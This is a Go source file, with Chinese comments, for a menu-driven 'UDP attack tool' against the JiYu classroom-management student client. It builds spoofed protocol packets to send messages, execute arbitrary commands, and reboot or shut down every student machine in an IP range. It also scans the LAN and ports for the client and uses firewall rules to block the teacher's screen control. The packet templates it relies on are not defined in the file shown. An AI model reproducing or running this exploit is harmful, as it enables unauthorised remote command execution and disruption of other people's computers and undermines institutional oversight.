package main

import (
	"bufio"
	"fmt"
	"net"
	"os"
	"os/exec"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"
)

// formatB4Send 将内容格式化为无 BOM 的 UTF-16LE 编码字节数组
func formatB4Send(content string) []byte {
	runes := []rune(content)
	res := make([]byte, len(runes)*2)
	for i, r := range runes {
		res[i*2] = byte(r & 0xFF)
		res[i*2+1] = byte(r >> 8)
	}
	return res
}

// getIP 解析传入的 IP 字符串，支持单个 IP、IP 段 (192.168.1.1-50) 和 CIDR (/24)
func getIP(ipStr string) []string {
	var targetHost []string
	if !strings.Contains(ipStr, ".") {
		fmt.Println("\n输入的 IP 格式错误。")
		os.Exit(0)
	}
	if strings.Contains(ipStr, "-") {
		parts := strings.Split(ipStr, "-")
		if len(parts) != 2 {
			return targetHost
		}
		ipBase := parts[0]
		endPart := parts[1]
		endIP, _ := strconv.Atoi(endPart)
		if endIP > 254 {
			endIP = 254
		}
		baseParts := strings.Split(ipBase, ".")
		startIP, _ := strconv.Atoi(baseParts[3])
		for i := startIP; i <= endIP; i++ {
			baseParts[3] = strconv.Itoa(i)
			targetHost = append(targetHost, strings.Join(baseParts, "."))
		}
	} else if strings.Contains(ipStr, "/24") {
		baseParts := strings.Split(strings.Split(ipStr, "/")[0], ".")
		for i := 1; i <= 254; i++ {
			baseParts[3] = strconv.Itoa(i)
			targetHost = append(targetHost, strings.Join(baseParts, "."))
		}
	} else {
		targetHost = append(targetHost, ipStr)
	}
	return targetHost
}

// pkgSendlist 将命令类型与内容打包为完整的极域可接收数据包
func pkgSendlist(cmdtype, content string) []byte {
	arrs := formatB4Send(content)
	var result []byte
	if cmdtype == "-msg" {
		result = make([]byte, len(store0))
		copy(result, store0)
		index := 56
		for _, elem := range arrs {
			if index < len(result) {
				result[index] = elem
				index++
			}
		}
	} else if cmdtype == "-c" {
		result = make([]byte, len(store1))
		copy(result, store1)
		index := 578
		for _, elem := range arrs {
			if index < len(result) {
				result[index] = elem
				index++
			}
		}
	}
	return result
}

// sendPayloads 发送 UDP 数据包到指定目标
func sendPayloads(sendList [][]byte, targetIP string, port int, loops int, interval int) {
	if len(sendList) == 0 {
		fmt.Println("[-] 错误：没有可发送的数据包。")
		return
	}
	targets := getIP(targetIP)

	for times := 0; times < loops; times++ {
		for _, ip := range targets {
			addr := fmt.Sprintf("%s:%d", ip, port)
			conn, err := net.Dial("udp", addr)
			if err != nil {
				continue
			}
			for _, payload := range sendList {
				conn.Write(payload)
			}
			conn.Close()
		}
		if loops == 1 {
			fmt.Println("发送成功！")
			return
		}
		fmt.Printf("第 %d 次执行完毕\n", times+1)
		if times != loops-1 {
			time.Sleep(time.Duration(interval) * time.Second)
		}
	}
}

// singleCommand 执行针对本机或极域环境的特殊命令
func singleCommand(cmd string) {
	if cmd == "g" {
		addrs, err := net.InterfaceAddrs()
		if err == nil {
			fmt.Println("\n本机的 IP 地址有:")
			for _, addr := range addrs {
				if ipnet, ok := addr.(*net.IPNet); ok && !ipnet.IP.IsLoopback() {
					if ipnet.IP.To4() != nil {
						fmt.Println(ipnet.IP.String())
					}
				}
			}
		}
		if runtime.GOOS == "windows" {
			out, _ := exec.Command("cmd", "/c", "tasklist|find \"Student\"").Output()
			if len(out) > 0 {
				fmt.Println("\n检测到学生端进程:")
				fmt.Println(string(out))
			} else {
				fmt.Println("\n本地未检测到学生端进程。")
			}
		} else {
			fmt.Println("\n提示：学生端端口检测仅在 Windows 上受支持。")
		}
	} else if cmd == "break" {
		if runtime.GOOS == "windows" {
			exec.Command("sc", "config", "MpsSvc", "start=", "auto").Run()
			exec.Command("net", "start", "MpsSvc").Run()
			exec.Command("netsh", "advfirewall", "set", "allprofiles", "state", "on").Run()
			exec.Command("netsh", "advfirewall", "firewall", "set", "rule", "name=\"StudentMain.exe\"", "new", "action=block").Run()
			fmt.Println("已脱离屏幕控制（启用防火墙隔离）。")
		} else {
			fmt.Println("[-] 脱离控制功能仅限 Windows 系统使用。")
		}
	} else if cmd == "continue" {
		if runtime.GOOS == "windows" {
			exec.Command("netsh", "advfirewall", "firewall", "set", "rule", "name=\"StudentMain.exe\"", "new", "action=allow").Run()
			fmt.Println("已恢复屏幕控制。")
		} else {
			fmt.Println("[-] 恢复控制功能仅限 Windows 系统使用。")
		}
	}
}

// lanToolWithNames 扫描局域网内的活动 IP 及其计算机名称
func lanToolWithNames() {
	fmt.Println("[+] 正在扫描局域网内设备（解析主机名可能需要几秒钟）...")
	var out []byte
	if runtime.GOOS == "windows" {
		out, _ = exec.Command("arp", "-a").CombinedOutput()
	} else {
		out, _ = exec.Command("arp", "-n").CombinedOutput()
	}

	re := regexp.MustCompile(`\b(?:\d{1,3}\.){3}\d{1,3}\b`)
	ips := re.FindAllString(string(out), -1)

	ipMap := make(map[string]bool)
	var uniqueIps []string
	for _, ip := range ips {
		// 忽略广播或多播地址
		if ip == "255.255.255.255" || strings.HasPrefix(ip, "224.") || strings.HasPrefix(ip, "239.") {
			continue
		}
		if !ipMap[ip] {
			ipMap[ip] = true
			uniqueIps = append(uniqueIps, ip)
		}
	}

	var wg sync.WaitGroup
	var mu sync.Mutex
	results := make(map[string]string)

	for _, ip := range uniqueIps {
		wg.Add(1)
		go func(ipAddr string) {
			defer wg.Done()
			names, err := net.LookupAddr(ipAddr)
			name := "未知"
			if err == nil && len(names) > 0 {
				name = strings.TrimRight(names[0], ".")
			}
			mu.Lock()
			results[ipAddr] = name
			mu.Unlock()
		}(ip)
	}
	wg.Wait()

	fmt.Printf("%-20s %s\n", "IP 地址", "计算机名 (NetBIOS/DNS)")
	fmt.Println(strings.Repeat("-", 50))
	for _, ip := range uniqueIps {
		fmt.Printf("%-20s %s\n", ip, results[ip])
	}
}

// portScan 对指定 IP 进行端口扫描，发送极域协议数据包探测学生端监听端口
// 原理：向每个端口发送极域的消息数据包（store0），然后等待 UDP 回包。
// 如果目标端口有极域学生端在监听，可能会回复数据或者 ICMP 不会拒绝。
// 同时也尝试 TCP 连接探测（极域也有 TCP 端口），双管齐下。
func portScan(targetIP string, startPort, endPort int, timeout time.Duration) {
	fmt.Printf("\n[+] 正在扫描 %s 的端口 %d-%d ...\n", targetIP, startPort, endPort)
	fmt.Printf("[+] 超时时间: %v / 端口\n\n", timeout)

	// 极域常见端口列表（优先检测）
	commonPorts := []int{4705, 4711, 4600, 4605, 4610, 4615, 4620, 4625, 4700, 4710, 4715, 4720}

	var foundPorts []int
	var mu sync.Mutex
	var wg sync.WaitGroup

	// 并发工作线程数
	semaphore := make(chan struct{}, 100)

	scanPort := func(port int) {
		defer wg.Done()
		semaphore <- struct{}{}
		defer func() { <-semaphore }()

		// 方法1：UDP 探测 - 发送极域数据包看是否有回复
		udpAddr := fmt.Sprintf("%s:%d", targetIP, port)
		udpConn, err := net.DialTimeout("udp", udpAddr, timeout)
		if err == nil {
			// 发送一个极域消息探测包
			probe := make([]byte, len(store0))
			copy(probe, store0)
			udpConn.Write(probe)
			udpConn.SetReadDeadline(time.Now().Add(timeout))
			buf := make([]byte, 1024)
			n, readErr := udpConn.Read(buf)
			udpConn.Close()
			if readErr == nil && n > 0 {
				// 检查回复是否包含极域协议头 "DMOC"
				if n >= 4 && buf[0] == 0x44 && buf[1] == 0x4d && buf[2] == 0x4f && buf[3] == 0x43 {
					mu.Lock()
					foundPorts = append(foundPorts, port)
					fmt.Printf("  [!!!] 端口 %d - 检测到极域学生端响应 (UDP, DMOC协议确认)\n", port)
					mu.Unlock()
					return
				}
				mu.Lock()
				foundPorts = append(foundPorts, port)
				fmt.Printf("  [!]   端口 %d - UDP 有回复 (%d 字节)\n", port, n)
				mu.Unlock()
				return
			}
		}

		// 方法2：TCP 连接探测
		tcpAddr := fmt.Sprintf("%s:%d", targetIP, port)
		tcpConn, err := net.DialTimeout("tcp", tcpAddr, timeout)
		if err == nil {
			tcpConn.Close()
			mu.Lock()
			foundPorts = append(foundPorts, port)
			fmt.Printf("  [*]   端口 %d - TCP 开放\n", port)
			mu.Unlock()
		}
	}

	// 先扫描常见的极域端口
	fmt.Println("--- 阶段一：扫描极域常见端口 ---")
	for _, port := range commonPorts {
		if port >= startPort && port <= endPort {
			wg.Add(1)
			go scanPort(port)
		}
	}
	wg.Wait()

	// 再扫描剩余端口范围
	fmt.Println("--- 阶段二：扫描全范围端口 ---")
	scanned := 0
	total := endPort - startPort + 1
	for port := startPort; port <= endPort; port++ {
		// 跳过已经在常见端口中扫描过的
		isCommon := false
		for _, cp := range commonPorts {
			if port == cp {
				isCommon = true
				break
			}
		}
		if isCommon {
			continue
		}
		wg.Add(1)
		go scanPort(port)
		scanned++
		// 每扫描 500 个端口打印一次进度
		if scanned%500 == 0 {
			fmt.Printf("  [进度] 已扫描 %d/%d 个端口...\n", scanned, total)
		}
	}
	wg.Wait()

	// 汇总结果
	fmt.Println("\n" + strings.Repeat("=", 50))
	if len(foundPorts) == 0 {
		fmt.Println("[结果] 未发现开放端口。目标可能未运行极域学生端或端口不在扫描范围内。")
	} else {
		fmt.Printf("[结果] 在 %s 上发现 %d 个可能的开放端口:\n", targetIP, len(foundPorts))
		for _, p := range foundPorts {
			fmt.Printf("  -> 端口 %d\n", p)
		}
		fmt.Println("\n提示：极域默认端口为 4705，如以上端口含有极域协议确认 (DMOC)，")
		fmt.Println("则该端口即为学生端监听端口，可在后续操作中使用 -p 参数指定。")
	}
	fmt.Println(strings.Repeat("=", 50))
}

// displayMenu 打印交互式主菜单
func displayMenu() string {
	menu := `
==================== 极域 UDP 攻击工具 (Go 跨平台版) ====================
1. 发送消息 (-msg)
2. 执行命令 (-c)
3. 高级选项 (-e) [r: 重启, s: 关机, g: 获取信息, break: 脱离控制, continue: 恢复控制]
4. 局域网探测 - 列出局域网内活跃 IP 及计算机名
5. 端口扫描 - 探测指定 IP 上的极域学生端监听端口
6. 退出程序
=========================================================================
`
	fmt.Print(menu)
	fmt.Print("请输入您的选择 (1-6): ")
	reader := bufio.NewReader(os.Stdin)
	choice, _ := reader.ReadString('\n')
	return strings.TrimSpace(choice)
}

func main() {
	reader := bufio.NewReader(os.Stdin)

	for {
		choice := displayMenu()
		if choice == "6" {
			fmt.Println("退出程序。")
			break
		}
		if choice == "4" {
			lanToolWithNames()
			continue
		}
		if choice == "5" {
			fmt.Print("请输入要扫描的目标 IP 地址 (单个IP): ")
			ipInput, _ := reader.ReadString('\n')
			ipInput = strings.TrimSpace(ipInput)
			if ipInput == "" {
				fmt.Println("[-] IP 地址不能为空")
				continue
			}

			fmt.Print("请输入起始端口 [默认回车为 4600]: ")
			startStr, _ := reader.ReadString('\n')
			startPort := 4600
			if strings.TrimSpace(startStr) != "" {
				startPort, _ = strconv.Atoi(strings.TrimSpace(startStr))
			}

			fmt.Print("请输入结束端口 [默认回车为 4730]: ")
			endStr, _ := reader.ReadString('\n')
			endPort := 4730
			if strings.TrimSpace(endStr) != "" {
				endPort, _ = strconv.Atoi(strings.TrimSpace(endStr))
			}

			fmt.Print("每端口超时时间(毫秒) [默认回车为 500]: ")
			toStr, _ := reader.ReadString('\n')
			timeoutMs := 500
			if strings.TrimSpace(toStr) != "" {
				timeoutMs, _ = strconv.Atoi(strings.TrimSpace(toStr))
			}

			portScan(ipInput, startPort, endPort, time.Duration(timeoutMs)*time.Millisecond)
			continue
		}

		if choice == "1" || choice == "2" {
			fmt.Print("请输入目标 IP 地址 (支持单IP如 192.168.1.10，范围如 192.168.1.10-50，或网段 192.168.1.0/24): ")
			ipInput, _ := reader.ReadString('\n')
			ipInput = strings.TrimSpace(ipInput)
			if ipInput == "" {
				fmt.Println("[-] IP 地址不能为空")
				continue
			}

			fmt.Print("请输入目标端口 [默认回车为 4705]: ")
			portInput, _ := reader.ReadString('\n')
			portInput = strings.TrimSpace(portInput)
			port := 4705
			if portInput != "" {
				port, _ = strconv.Atoi(portInput)
			}

			switch choice {
			case "1":
				fmt.Print("请输入要发送的消息内容: ")
				msg, _ := reader.ReadString('\n')
				msg = strings.TrimSpace(msg)
				fmt.Print("发送循环次数 [默认回车为 1 次]: ")
				loopsStr, _ := reader.ReadString('\n')
				loops := 1
				if strings.TrimSpace(loopsStr) != "" {
					loops, _ = strconv.Atoi(strings.TrimSpace(loopsStr))
				}
				sendList := [][]byte{pkgSendlist("-msg", msg)}
				sendPayloads(sendList, ipInput, port, loops, 22)
			case "2":
				fmt.Print("请输入要执行的命令: ")
				cmd, _ := reader.ReadString('\n')
				cmd = strings.TrimSpace(cmd)
				sendList := [][]byte{pkgSendlist("-c", cmd)}
				sendPayloads(sendList, ipInput, port, 1, 22)
			}
		} else if choice == "3" {
			fmt.Print("请输入要执行的高级选项 (r/s/g/break/continue): ")
			opt, _ := reader.ReadString('\n')
			opt = strings.TrimSpace(opt)
			if opt == "g" || opt == "break" || opt == "continue" {
				singleCommand(opt)
				continue
			} else if opt == "r" || opt == "s" {
				fmt.Print("请输入目标 IP 地址 (单IP、范围或网段/24): ")
				ipInput, _ := reader.ReadString('\n')
				ipInput = strings.TrimSpace(ipInput)
				if ipInput == "" {
					fmt.Println("[-] IP 地址不能为空")
					continue
				}

				fmt.Print("请输入目标端口 [默认回车为 4705]: ")
				portInput, _ := reader.ReadString('\n')
				portInput = strings.TrimSpace(portInput)
				port := 4705
				if portInput != "" {
					port, _ = strconv.Atoi(portInput)
				}

				if opt == "r" {
					sendList := [][]byte{store2}
					sendPayloads(sendList, ipInput, port, 1, 22)
				} else if opt == "s" {
					sendList := [][]byte{store3}
					sendPayloads(sendList, ipInput, port, 1, 22)
				}
			} else {
				fmt.Println("[-] 无效的高级选项。")
			}
		} else {
			fmt.Println("无效的选择，请重新输入。")
		}
	}
}
